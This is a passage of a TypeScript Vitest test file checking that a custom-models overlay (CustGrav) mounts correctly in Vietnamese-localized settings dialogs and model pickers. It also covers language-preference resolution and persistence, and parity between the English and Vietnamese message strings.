      globalThis.HTMLElement = prevHTMLElement;
      globalThis.Element = prevElement;
    }
  });
});

describe('localized host Settings and picker recognition', () => {
  it('mounts on Vietnamese Settings dialog/tabpanel, rejects chat or hidden Settings, and reacts to in-place heading/tab changes without duplicates', async () => {
    const f = await fixture(
      '<main data-testid="conversation-view"><div role="article"><h2>Mô hình &amp; Mức sử dụng</h2><span>Máy chủ MCP</span></div></main>' +
        '<div role="dialog" aria-label="Cài đặt" id="vi-settings-dialog">' +
        '<div role="tabpanel" id="vi-tab-general"><h2 id="vi-heading">Chung</h2></div>' +
        '<div role="tabpanel" id="vi-tab-models" hidden><section id="vi-models-section"><h2>Mô hình\u00a0&\u00a0Mức sử dụng</h2></section></div>' +
        '</div>' +
        '<div role="dialog" aria-label="Cài đặt" style="display:none"><section><h2>Mô hình &amp; Mức sử dụng</h2></section></div>',
      [model],
      'http://127.0.0.1:54321/c/conversation-1?settingsOpen=true',
    );

    // Initially #vi-tab-models is hidden and #vi-tab-general says "Chung" -> must not mount yet
    expect(f.document.getElementById('agy-custom-models-section')).toBeNull();

    // Switch tab by unhiding #vi-tab-models -> mounts once inside #vi-models-section
    const modelsTab = f.document.getElementById('vi-tab-models')!;
    const generalTab = f.document.getElementById('vi-tab-general')!;
    generalTab.hidden = true;
    modelsTab.hidden = false;
    await vi.waitFor(() => {
      expect(f.document.querySelector('#vi-models-section > #agy-custom-models-section')).toBeTruthy();
    });
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
    expect(f.document.querySelector('[data-testid="conversation-view"] #agy-custom-models-section')).toBeNull();

    // Switch back to general tab, then mutate its heading Text node in-place -> remounts there
    modelsTab.hidden = true;
    generalTab.hidden = false;
    await vi.waitFor(() => expect(f.document.getElementById('agy-custom-models-section')).toBeNull());

    const headingText = f.document.getElementById('vi-heading')!.firstChild as Text;
    headingText.data = 'Mô hình & Mức sử dụng';
    await vi.waitFor(() => {
      expect(f.document.querySelector('#vi-tab-general > #agy-custom-models-section')).toBeTruthy();
    });
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);

    // Mutate Text node in-place away from Settings heading -> unmounts cleanly
    headingText.data = 'Giao diện';
    await vi.waitFor(() => expect(f.document.getElementById('agy-custom-models-section')).toBeNull());

    // Close and reopen dialog via display style
    modelsTab.hidden = false;
    await vi.waitFor(() => {
      expect(f.document.querySelector('#vi-models-section > #agy-custom-models-section')).toBeTruthy();
    });
    const dialog = f.document.getElementById('vi-settings-dialog')!;
    dialog.style.display = 'none';
    await vi.waitFor(() => expect(f.document.getElementById('agy-custom-models-section')).toBeNull());
    dialog.style.display = '';
    await vi.waitFor(() => {
      expect(f.document.querySelector('#vi-models-section > #agy-custom-models-section')).toBeTruthy();
    });
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
  });

  it('mounts on [data-testid="settings-view"] with Vietnamese MCP heading or Refresh quota fallback and ignores CustGrav overlays on /settings', async () => {
    const f = await fixture(
      '<div data-testid="settings-view"><section id="vi-mcp-section"><h3>Máy chủ MCP</h3><button>Làm mới</button></section></div>',
      [model],
      'http://127.0.0.1:54321/c/conversation-2',
    );
    expect(f.document.querySelector('#vi-mcp-section > #agy-custom-models-section')).toBeTruthy();

    // Legacy /settings route with "Làm mới dữ liệu Quota và Credit" + MCP evidence and stacked CustGrav modal overlay
    const f2 = await fixture(
      '<main id="legacy-vi-wrap"><div><div><button aria-label="Làm mới dữ liệu Quota và Credit"></button><span>Model Context Protocol</span></div></div></main>' +
        '<div class="agy-modal-overlay agy-modal-stacked"><h2>Mô hình &amp; Mức sử dụng</h2></div>',
      [model],
      'http://127.0.0.1:54321/settings',
    );
    expect(f2.document.querySelector('#legacy-vi-wrap > #agy-custom-models-section')).toBeTruthy();
    expect(f2.document.querySelector('.agy-modal-overlay #agy-custom-models-section')).toBeNull();
  });

  it('recognizes Vietnamese role triggers, primary model menu without testids, BYOK status, and excludes Vietnamese effort/usage submenus', async () => {
    const astraModel = {
      ...model,
      name: 'models/codex-62-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-5.4-astra',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const f = await fixture(
      '<div role="dialog" aria-label="Cài đặt">' +
        '<section id="vi-settings"><h2>Mô hình &amp; Mức sử dụng</h2>' +
        '<div><div><span>Model Orchestrator</span></div><button id="vi-orch-trigger" type="button" aria-haspopup="menu" aria-controls="vi-orch-menu"><span>Codex 6.2 Astra</span></button></div>' +
        '<div><div><span>Model Executor</span></div><button id="vi-exec-trigger" type="button" aria-haspopup="listbox" aria-controls="vi-exec-menu"><span>Gemini 4 Neon<span class="opacity-70"> High</span></span></button></div>' +
        '</section>' +
        '<section data-testid="api-keys-section"><span data-testid="api-keys-status-badge" id="vi-byok-badge">Không hoạt động</span></section>' +
        '</div>',
      [astraModel],
      'http://127.0.0.1:54321/c/conversation-vi',
    );

    const byokNotice = f.document.getElementById('agy-byok-notice')!;
    expect(byokNotice.hidden).toBe(true);
    const badge = f.document.getElementById('vi-byok-badge')!;
    (badge.firstChild as Text).data = 'Đang hoạt động';
    await vi.waitFor(() => expect(byokNotice.hidden).toBe(false));

    const orchTrigger = f.document.getElementById('vi-orch-trigger')!;
    await vi.waitFor(() => {
      expect(orchTrigger.querySelector('.agy-custom-model-icon')).toBeTruthy();
      expect(orchTrigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' Low');
    });

    // Primary menu without data-testid/aria-controls using Vietnamese labels ("Mô hình" + "Xem mức sử dụng")
    const primaryMenu = f.document.createElement('div');
    primaryMenu.setAttribute('role', 'menu');
    primaryMenu.setAttribute('data-state', 'open');
    primaryMenu.innerHTML =
      '<div>Mô hình</div>' +
      '<div id="vi-primary-astra" role="menuitem" data-model="models/codex-62-astra"><span>Codex 6.2 Astra</span></div>' +
      '<div role="menuitem" aria-haspopup="menu">Xem mức sử dụng</div>';

    // Role dropdown menu linked to Model Orchestrator trigger
    const orchMenu = f.document.createElement('div');
    orchMenu.id = 'vi-orch-menu';
    orchMenu.setAttribute('role', 'menu');
    orchMenu.setAttribute('aria-labelledby', 'vi-orch-trigger');
    orchMenu.innerHTML = '<div id="vi-orch-astra" role="menuitemradio"><span>Codex 6.2 Astra</span></div>';

    // Excluded Vietnamese submenus: Mức độ suy luận, Mức sử dụng, Xem mức sử dụng (both without testid)
    const viEffortSub = f.document.createElement('div');
    viEffortSub.setAttribute('role', 'menu');
    viEffortSub.setAttribute('data-nested', '');
    viEffortSub.innerHTML =
      '<div>Mức độ suy luận</div><div role="menuitemradio">Thấp</div><div role="menuitemradio">Cao</div>';

    const viUsageTrigger = f.document.createElement('div');
    viUsageTrigger.id = 'vi-usage-trigger';
    viUsageTrigger.setAttribute('role', 'menuitem');
    viUsageTrigger.textContent = 'Xem mức sử dụng';
    const viUsageSub = f.document.createElement('div');
    viUsageSub.setAttribute('role', 'menu');
    viUsageSub.setAttribute('aria-labelledby', 'vi-usage-trigger');
    viUsageSub.innerHTML = '<div>Mức sử dụng</div><div role="menuitem"><span>Codex 6.2 Astra</span></div>';

    f.document.body.append(primaryMenu, orchMenu, viEffortSub, viUsageTrigger, viUsageSub);
    await vi.waitFor(() => {
      expect(primaryMenu.querySelector('.agy-model-search-input')).toBeTruthy();
      expect(f.document.getElementById('vi-primary-astra')?.querySelector('.agy-reasoning-control')).toBeTruthy();
      expect(f.document.getElementById('vi-orch-astra')?.querySelector('.agy-reasoning-control')).toBeTruthy();
    });
    expect(viEffortSub.querySelector('.agy-model-search-input')).toBeNull();
    expect(viEffortSub.querySelector('.agy-reasoning-control')).toBeNull();
    expect(viUsageSub.querySelector('.agy-model-search-input')).toBeNull();
    expect(viUsageSub.querySelector('.agy-reasoning-control')).toBeNull();
  });

  it('excludes unlinked View Usage submenus, skips hidden refresh buttons, recognizes Vietnamese Refresh Quota labels, and refreshes on Vietnamese unavailable-model effort errors', async () => {
    let refreshClicks = 0;
    let getModelsCalls = 0;
    const effortModel = {
      ...model,
      name: 'models/vi-effort',
      displayName: 'VI Effort',
      externalModelName: 'gpt-vi',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'high'],
    };
    const f = await fixture(
      '<div data-testid="settings-view"><section id="vi-quota-sec"><span>Máy chủ MCP</span>' +
        '<button id="hidden-refresh" hidden>Làm mới</button>' +
        '<button id="vi-refresh-btn" type="button">Làm mới quota</button>' +
        '</section></div>',
      [effortModel],
      'http://127.0.0.1:54321/c/conversation-vi-2',
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-custom-models', () => {
          getModelsCalls++;
          return [structuredClone(effortModel)];
        });
        setHandler('storage:set-model-reasoning-effort', () => ({
          success: false,
          error: 'Mô hình đã chọn không khả dụng',
        }));
      },
    );

    expect(f.document.querySelector('#vi-quota-sec > #agy-custom-models-section')).toBeTruthy();
    f.document.getElementById('hidden-refresh')!.addEventListener('click', () => {
      throw new Error('Must not click hidden refresh button');
    });
    f.document.getElementById('vi-refresh-btn')!.addEventListener('click', () => {
      refreshClicks++;
    });
    await f.click('Tắt', f.document.getElementById('agy-custom-models-content')!);
    expect(refreshClicks).toBe(1);

    // Unlinked Usage submenu titled "Xem mức sử dụng" (no aria-labelledby, no aria-label, no data-testid)
    const unlinkedUsageSub = f.document.createElement('div');
    unlinkedUsageSub.setAttribute('role', 'menu');
    unlinkedUsageSub.setAttribute('data-state', 'open');
    unlinkedUsageSub.innerHTML = '<div>Xem mức sử dụng</div><div role="menuitem"><span>VI Effort</span></div>';
    // Real primary menu
    const primaryMenu = f.document.createElement('div');
    primaryMenu.setAttribute('role', 'menu');
    primaryMenu.setAttribute('data-state', 'open');
    primaryMenu.innerHTML =
      '<div>Mô hình</div>' +
      '<div id="vi-effort-row" role="menuitem" data-model="models/vi-effort"><span>VI Effort</span></div>' +
      '<div role="menuitem" aria-haspopup="menu">Xem mức sử dụng</div>';

    f.document.body.append(unlinkedUsageSub, primaryMenu);
    await vi.waitFor(() => {
      expect(f.document.getElementById('vi-effort-row')?.querySelector('.agy-reasoning-control')).toBeTruthy();
    });
    expect(unlinkedUsageSub.querySelector('.agy-reasoning-control')).toBeNull();
    expect(unlinkedUsageSub.querySelector('.agy-model-search-input')).toBeNull();

    // Clicking effort option with Vietnamese "không khả dụng" error must invalidate cache and re-fetch models
    const callsBeforeError = getModelsCalls;
    primaryMenu.querySelector<HTMLElement>('.agy-reasoning-trigger')!.click();
    await settle();
    const panel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    panel.querySelector<HTMLButtonElement>('[data-effort="high"]')!.click();
    await vi.waitFor(() => {
      expect(getModelsCalls).toBeGreaterThan(callsBeforeError);
    });
  });

  it('distinguishes Role menus from Usage submenus with and without data-testid, keeps Model ID immutable, and maps VI effort select options to canonical values', async () => {
    const savedPayloads: Record<string, unknown>[] = [];
    const targetModel = {
      ...model,
      name: 'models/edit-effort-vi',
      displayName: 'Model X',
      externalModelName: 'immutable-ext-id',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'high', 'xhigh'],
    };
    const f = await fixture(
      '<div role="dialog" aria-label="Cài đặt">' +
        '<section id="settings-vi-i18n04"><h2>Mô hình &amp; Mức sử dụng</h2>' +
        '<div data-testid="orchestrator-model">' +
        '<button id="tid-orch-trigger" type="button" aria-haspopup="menu" aria-controls="tid-orch-menu"><span>Model X</span></button>' +
        '</div>' +
        '<div id="notid-orch-wrap"><div><span>Model Orchestrator</span></div>' +
        '<button id="notid-orch-trigger" type="button" aria-haspopup="menu" aria-controls="notid-orch-menu"><span>Model X</span></button>' +
        '</div>' +
        '</section></div>',
      [targetModel],
      'http://127.0.0.1:54321/c/conversation-i18n04',
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        const origSave = fSaveHandler;
        function fSaveHandler(entry: unknown) {
          savedPayloads.push(structuredClone(entry as Record<string, unknown>));
          return { success: true };
        }
        setHandler('storage:save-custom-model', origSave);
      },
    );

    // 1. Paired comparison WITH data-testid
    const tidOrchMenu = f.document.createElement('div');
    tidOrchMenu.id = 'tid-orch-menu';
    tidOrchMenu.setAttribute('role', 'menu');
    tidOrchMenu.setAttribute('aria-labelledby', 'tid-orch-trigger');
    tidOrchMenu.innerHTML = '<div id="tid-orch-row" role="menuitemradio"><span>Model X</span></div>';

    const tidUsageTrigger = f.document.createElement('div');
    tidUsageTrigger.id = 'tid-usage-trigger';
    tidUsageTrigger.setAttribute('role', 'menuitem');
    tidUsageTrigger.setAttribute('data-testid', 'model-selector-view-usage');
    tidUsageTrigger.textContent = 'View Usage';
    const tidUsageMenu = f.document.createElement('div');
    tidUsageMenu.id = 'tid-usage-menu';
    tidUsageMenu.setAttribute('role', 'menu');
    tidUsageMenu.setAttribute('aria-labelledby', 'tid-usage-trigger');
    tidUsageMenu.innerHTML =
      '<div data-testid="model-selector-usage">Usage</div><div role="menuitem"><span>Model X</span></div>';

    // 2. Paired comparison WITHOUT data-testid
    const notidOrchMenu = f.document.createElement('div');
    notidOrchMenu.id = 'notid-orch-menu';
    notidOrchMenu.setAttribute('role', 'menu');
    notidOrchMenu.setAttribute('aria-labelledby', 'notid-orch-trigger');
    notidOrchMenu.innerHTML = '<div id="notid-orch-row" role="menuitemradio"><span>Model X</span></div>';

    const notidUsageMenu = f.document.createElement('div');
    notidUsageMenu.id = 'notid-usage-menu';
    notidUsageMenu.setAttribute('role', 'menu');
    notidUsageMenu.setAttribute('data-state', 'open');
    notidUsageMenu.innerHTML = '<div>Mức sử dụng</div><div role="menuitem"><span>Model X</span></div>';

    f.document.body.append(tidOrchMenu, tidUsageTrigger, tidUsageMenu, notidOrchMenu, notidUsageMenu);
    await vi.waitFor(() => {
      expect(f.document.getElementById('tid-orch-row')?.querySelector('.agy-reasoning-control')).toBeTruthy();
      expect(f.document.getElementById('notid-orch-row')?.querySelector('.agy-reasoning-control')).toBeTruthy();
    });
    expect(tidOrchMenu.querySelector('.agy-model-search-input')).toBeNull();
    expect(notidOrchMenu.querySelector('.agy-model-search-input')).toBeNull();
    expect(tidUsageMenu.querySelector('.agy-reasoning-control')).toBeNull();
    expect(tidUsageMenu.querySelector('.agy-model-search-input')).toBeNull();
    expect(notidUsageMenu.querySelector('.agy-reasoning-control')).toBeNull();
    expect(notidUsageMenu.querySelector('.agy-model-search-input')).toBeNull();
    tidOrchMenu.remove();
    tidUsageTrigger.remove();
    tidUsageMenu.remove();
    notidOrchMenu.remove();
    notidUsageMenu.remove();

    // 3. Edit effort in Add/Edit modal in Vietnamese: canonical option values + immutable Model ID on save
    await f.click('Sửa', f.document.getElementById('agy-custom-models-content')!);
    const modal = f.document.getElementById('agy-modal-card')!;
    const effortSelect = f.document.getElementById('agy-reasoning-effort') as HTMLSelectElement;
    expect(Array.from(effortSelect.options).map((o) => o.value)).toEqual(['', 'low', 'high', 'xhigh']);
    expect(Array.from(effortSelect.options).map((o) => o.textContent)).toEqual([
      'Mặc định nhà cung cấp',
      'Thấp',
      'Cao',
      'Rất cao',
    ]);
    expect(f.input('agy-model-id').value).toBe('immutable-ext-id');

    effortSelect.value = 'xhigh';
    effortSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await f.click('Lưu mô hình', modal);
    expect(savedPayloads).toHaveLength(1);
    expect(savedPayloads[0]).toMatchObject({
      name: 'models/edit-effort-vi',
      externalModelName: 'immutable-ext-id',
      reasoningEffort: 'xhigh',
    });
  });
});

describe('CustGrav locale resolution, live bindings, and language preference', () => {
  function setNavigatorLanguage(dom: JSDOM, lang: string) {
    Object.defineProperty(dom.window.navigator, 'language', { configurable: true, get: () => lang });
  }

  it('resolves Auto precedence (html lang before navigator.language), persists manual override without clobbering prefs, and tolerates storage errors', async () => {
    // 1. html lang="vi-VN" wins over navigator.language="en-US"
    const viDoc = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'vi-VN';
      setNavigatorLanguage(dom, 'en-US');
    });
    expect(viDoc.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    expect(viDoc.document.getElementById('agy-add-model')?.textContent).toBe('Thêm mô hình');
    expect((viDoc.document.getElementById('agy-ui-language') as HTMLSelectElement).value).toBe('auto');

    // 2. html lang="en-US" wins over navigator.language="vi-VN"
    const enDoc = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'en-US';
      setNavigatorLanguage(dom, 'vi-VN');
    });
    expect(enDoc.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Custom Models');
    expect(enDoc.document.getElementById('agy-add-model')?.textContent).toBe('Add model');

    // 3. Empty, "und", and invalid html lang fall back to navigator.language
    for (const badHtmlLang of ['', 'und', 'UND-Latn', 'invalid']) {
      const fallbackVi = await fixture(undefined, [model], undefined, ({ dom }) => {
        if (badHtmlLang) dom.window.document.documentElement.lang = badHtmlLang;
        else dom.window.document.documentElement.removeAttribute('lang');
        setNavigatorLanguage(dom, 'vi-VN');
      });
      expect(fallbackVi.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    }

    // 4. Corrupt JSON or invalid language in localStorage falls back cleanly while preserving valid prefs
    const seededPrefs = {
      showConfig: false,
      showDisabled: false,
      collapsedGroups: ['openai\nhttps://provider.example/v1'],
      language: 'invalid-garbage',
      autoCheckUpdates: true,
      lastUpdateResult: {
        success: true,
        currentCommit: '0c5a962',
        latestCommit: '0c5a962',
        upToDate: true,
      },
    };
    const f = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'en-US';
      setNavigatorLanguage(dom, 'en-US');
      dom.window.localStorage.setItem('agy_custom_models_ui_prefs_v1', JSON.stringify(seededPrefs));
    });
    expect(f.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Custom Models');
    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    expect(langSelect.value).toBe('auto');
    expect(f.document.getElementById('agy-toggle-config')?.getAttribute('aria-checked')).toBe('false');
    expect(langSelect.closest('.agy-control-row')?.hidden).toBe(false);
    expect(f.document.getElementById('agy-controls-card')?.hidden).toBe(false);

    // Select 'vi' manually -> persists while keeping showConfig/showDisabled/collapsedGroups/lastUpdateResult
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    const savedRaw = f.dom.window.localStorage.getItem('agy_custom_models_ui_prefs_v1')!;
    const saved = JSON.parse(savedRaw);
    expect(saved).toMatchObject({
      showConfig: false,
      showDisabled: false,
      collapsedGroups: ['openai\nhttps://provider.example/v1'],
      language: 'vi',
      autoCheckUpdates: true,
    });
    expect(saved.lastUpdateResult?.latestCommit).toBe('0c5a962');

    // Reopening a fresh renderer with the saved prefs starts directly in 'vi' even on <html lang="en-US">
    const reopened = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'en-US';
      setNavigatorLanguage(dom, 'en-US');
      dom.window.localStorage.setItem('agy_custom_models_ui_prefs_v1', savedRaw);
    });
    expect(reopened.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    expect((reopened.document.getElementById('agy-ui-language') as HTMLSelectElement).value).toBe('vi');

    // Blocked localStorage.setItem must not crash and must still update current window UI
    const blocked = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'en-US';
      setNavigatorLanguage(dom, 'en-US');
      Object.defineProperty(dom.window.localStorage, 'setItem', {
        configurable: true,
        value: () => {
          throw new Error('QuotaExceededError');
        },
      });
    });
    const blockedSelect = blocked.document.getElementById('agy-ui-language') as HTMLSelectElement;
    blockedSelect.value = 'vi';
    blockedSelect.dispatchEvent(new blocked.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(blocked.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
  });

  it('switches en <-> vi <-> auto in-place on identical DOM nodes with zero IPC, protects only CustGrav roots, updates open tooltips, and detaches watchers on pagehide', async () => {
    let langObservedDisconnects = 0;
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [model],
      undefined,
      ({ dom }) => {
        dom.window.document.documentElement.lang = 'en-US';
        setNavigatorLanguage(dom, 'en-US');
        const origDisconnect = dom.window.MutationObserver.prototype.disconnect;
        dom.window.MutationObserver.prototype.disconnect = function () {
          langObservedDisconnects++;
          return origDisconnect.call(this);
        };
      },
    );
    await settle();

    const section = f.document.getElementById('agy-custom-models-section')!;
    const hostSettings = f.document.getElementById('settings')!;
    const heading = section.querySelector('h2')!;
    const addBtn = f.document.getElementById('agy-add-model')!;
    const searchInput = f.document.getElementById('agy-model-search') as HTMLInputElement;
    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    expect(Array.from(langSelect.options).map((o) => o.value)).toEqual(['auto', 'vi', 'en']);

    // Focus search input and type text + check protectUiRoot
    searchInput.value = 'prim';
    searchInput.focus();
    searchInput.setSelectionRange(2, 4);
    expect(section.getAttribute('translate')).toBe('no');
    expect(section.translate).toBe(false);
    expect(section.getAttribute('lang')).toBe('en');
    expect(hostSettings.hasAttribute('translate')).toBe(false);
    expect(f.document.body.hasAttribute('translate')).toBe(false);

    // Show tooltip on addBtn and switch language while tooltip is open
    addBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
    const tip = f.document.getElementById('agy-ui-tooltip')!;
    expect(tip.hidden).toBe(false);
    const enTipText = tip.textContent;
    expect(tip.getAttribute('translate')).toBe('no');
    expect(tip.getAttribute('lang')).toBe('en');

    const invokeCountBeforeSwitch = f.invoke.mock.calls.length;
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    // Same DOM nodes, zero extra IPC calls, input value + focus + caret preserved
    expect(f.invoke.mock.calls.length).toBe(invokeCountBeforeSwitch);
    expect(f.document.getElementById('agy-custom-models-section')).toBe(section);
    expect(section.querySelector('h2')).toBe(heading);
    expect(heading.textContent).toBe('Mô hình tùy chỉnh');
    expect(f.document.getElementById('agy-add-model')).toBe(addBtn);
    expect(addBtn.textContent).toBe('Thêm mô hình');
    expect(searchInput.value).toBe('prim');
    expect(f.document.activeElement).toBe(searchInput);
    expect(searchInput.selectionStart).toBe(2);
    expect(searchInput.selectionEnd).toBe(4);
    expect(section.getAttribute('lang')).toBe('vi');
    expect(tip.hidden).toBe(false);
    expect(tip.textContent).not.toBe(enTipText);
    expect(tip.getAttribute('lang')).toBe('vi');

    // Switch back to 'auto' and test dynamic <html lang> mutation + window languagechange
    langSelect.value = 'auto';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(heading.textContent).toBe('Custom Models');

    f.dom.window.document.documentElement.lang = 'vi-VN';
    await vi.waitFor(() => expect(heading.textContent).toBe('Mô hình tùy chỉnh'));

    f.dom.window.document.documentElement.removeAttribute('lang');
    setNavigatorLanguage(f.dom, 'en-US');
    f.dom.window.dispatchEvent(new f.dom.window.Event('languagechange'));
    await vi.waitFor(() => expect(heading.textContent).toBe('Custom Models'));

    // pagehide detaches languagechange listener and documentElement MutationObserver
    const removeSpy = vi.spyOn(f.dom.window, 'removeEventListener');
    const disconnectsBefore = langObservedDisconnects;
    f.dom.window.dispatchEvent(new f.dom.window.Event('pagehide'));
    expect(langObservedDisconnects).toBeGreaterThan(disconnectsBefore);
    expect(removeSpy.mock.calls.some(([type]) => type === 'languagechange')).toBe(true);

    setNavigatorLanguage(f.dom, 'vi-VN');
    f.dom.window.dispatchEvent(new f.dom.window.Event('languagechange'));
    f.dom.window.document.documentElement.lang = 'vi-VN';
    await settle();
    expect(heading.textContent).toBe('Custom Models');
  });

  it('maintains placeholder parity between enMessages and viMessages', async () => {
    const { enMessages, viMessages } = await import('../src/overlay/ui-messages');
    const extractPlaceholders = (text: string) => Array.from(text.matchAll(/\{([a-zA-Z0-9_]+)\}/g), (m) => m[1]).sort();
    const enKeys = Object.keys(enMessages).sort();
    const viKeys = Object.keys(viMessages).sort();
    expect(viKeys).toEqual(enKeys);
    for (const key of enKeys as (keyof typeof enMessages)[]) {
      expect(extractPlaceholders(viMessages[key]), `Placeholder mismatch for ${key}`).toEqual(
        extractPlaceholders(enMessages[key]),
      );
      expect(viMessages[key].trim().length, `Empty Vietnamese message for ${key}`).toBeGreaterThan(0);
    }
  });

  it('clears stale timestamp bindings when elements are rebound to text or title attributes', async () => {
    const { bindUiAttribute, bindUiTimestamp, initUiLocale, message, setUiElementText, setUiLanguagePreference } =
      await import('../src/overlay/i18n');
    const dom = new JSDOM('<!doctype html><html lang="en"><body><div id="host"></div></body></html>', {
      url: 'http://127.0.0.1:54321/',
    });
    const prevDocument = globalThis.document;
    const prevWindow = globalThis.window;
    globalThis.document = dom.window.document;
    globalThis.window = dom.window as unknown as Window & typeof globalThis;
    try {
      initUiLocale('en');
      const host = dom.window.document.getElementById('host')!;
      const textNodeEl = dom.window.document.createElement('span');
      const titleNodeEl = dom.window.document.createElement('span');
      host.append(textNodeEl, titleNodeEl);

      bindUiTimestamp(textNodeEl, 1_700_000_000_000, 'time');
      setUiElementText(textNodeEl, message('common.close'));

      bindUiTimestamp(titleNodeEl, 1_700_000_000_000, 'datetime', 'title');
      bindUiAttribute(titleNodeEl, 'title', message('common.save'));

      setUiLanguagePreference('vi');
      expect(textNodeEl.textContent).toBe('Đóng');
      expect(titleNodeEl.getAttribute('title')).toBe('Lưu');
    } finally {
      dom.window.dispatchEvent(new dom.window.Event('pagehide'));
      dom.window.close();
      globalThis.document = prevDocument;
      globalThis.window = prevWindow;
    }
  });

  it('handles malformed JSON prefs, legacy prefs without language key, and persists/reopens English on a Vietnamese host', async () => {
    // 1. Syntax-invalid JSON `"{bad"` in localStorage falls back cleanly to 'auto'
    const badJson = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'vi-VN';
      setNavigatorLanguage(dom, 'en-US');
      dom.window.localStorage.setItem('agy_custom_models_ui_prefs_v1', '{bad');
    });
    expect(badJson.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    expect((badJson.document.getElementById('agy-ui-language') as HTMLSelectElement).value).toBe('auto');

    // 2. Legacy prefs missing `language` key preserve showConfig/showDisabled/collapsedGroups/lastUpdateResult
    const legacyPrefs = {
      showConfig: false,
      showDisabled: false,
      collapsedGroups: ['openai\nhttps://provider.example/v1'],
      lastUpdateResult: {
        success: true,
        currentCommit: '0c5a962',
        latestCommit: '0c5a962',
        upToDate: true,
      },
    };
    const f = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'vi-VN';
      setNavigatorLanguage(dom, 'vi-VN');
      dom.window.localStorage.setItem('agy_custom_models_ui_prefs_v1', JSON.stringify(legacyPrefs));
    });
    expect(f.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    expect(langSelect.value).toBe('auto');
    expect(f.document.getElementById('agy-toggle-config')?.getAttribute('aria-checked')).toBe('false');
    expect(f.document.getElementById('agy-toggle-disabled')?.getAttribute('aria-checked')).toBe('false');

    // Switch manually to 'en' on Vietnamese host and verify legacy keys survive
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Custom Models');
    const persistedRaw = f.dom.window.localStorage.getItem('agy_custom_models_ui_prefs_v1')!;
    const persisted = JSON.parse(persistedRaw);
    expect(persisted).toMatchObject({
      showConfig: false,
      showDisabled: false,
      collapsedGroups: ['openai\nhttps://provider.example/v1'],
      language: 'en',
    });
    expect(persisted.lastUpdateResult?.latestCommit).toBe('0c5a962');

    // Reopen fresh renderer on <html lang="vi-VN"> + navigator.language='vi-VN' -> starts in 'en'
    const reopened = await fixture(undefined, [model], undefined, ({ dom }) => {
      dom.window.document.documentElement.lang = 'vi-VN';
      setNavigatorLanguage(dom, 'vi-VN');
      dom.window.localStorage.setItem('agy_custom_models_ui_prefs_v1', persistedRaw);
    });
    expect(reopened.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Custom Models');
    expect(reopened.document.getElementById('agy-add-model')?.textContent).toBe('Add model');
    expect((reopened.document.getElementById('agy-ui-language') as HTMLSelectElement).value).toBe('en');
  });
});

describe('CustGrav locale full-surface coverage and state preservation', () => {
  const googlePoolModel = (name: string, accountId: string) => ({
    name,
    displayName: `Google ${name}`,
    provider: 'google-cloudcode',
    apiUrl: 'https://cloudcode-pa.googleapis.com',
    externalModelName: 'gemini-3-flash',
    apiFormat: 'google' as const,
    apiKey: '',
    googlePool: { strategy: 'quota' },
    googleAccounts: [
      {
        id: accountId,
        email: 'shared@example.com',
        label: 'Work Account',
        authMode: 'antigravity',
        project: `proj-${accountId}`,
        cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
        accessToken: '********',
      },
    ],
  });

  it('localizes Settings, picker, effort pill, delete focus recovery, Edit/Discovery draft, Diagnostics, and Gateway while keeping raw errors and IDs', async () => {
    const literalDefaultModel = {
      ...model,
      name: 'models/literal-default',
      displayName: 'Default',
      externalModelName: 'gpt-default',
      reasoningEffort: 'high',
      defaultReasoningEffort: 'high',
      supportedReasoningEfforts: ['low', 'high', 'xhigh'],
    };
    const secondModel = {
      ...model,
      name: 'models/second',
      displayName: 'Second Model',
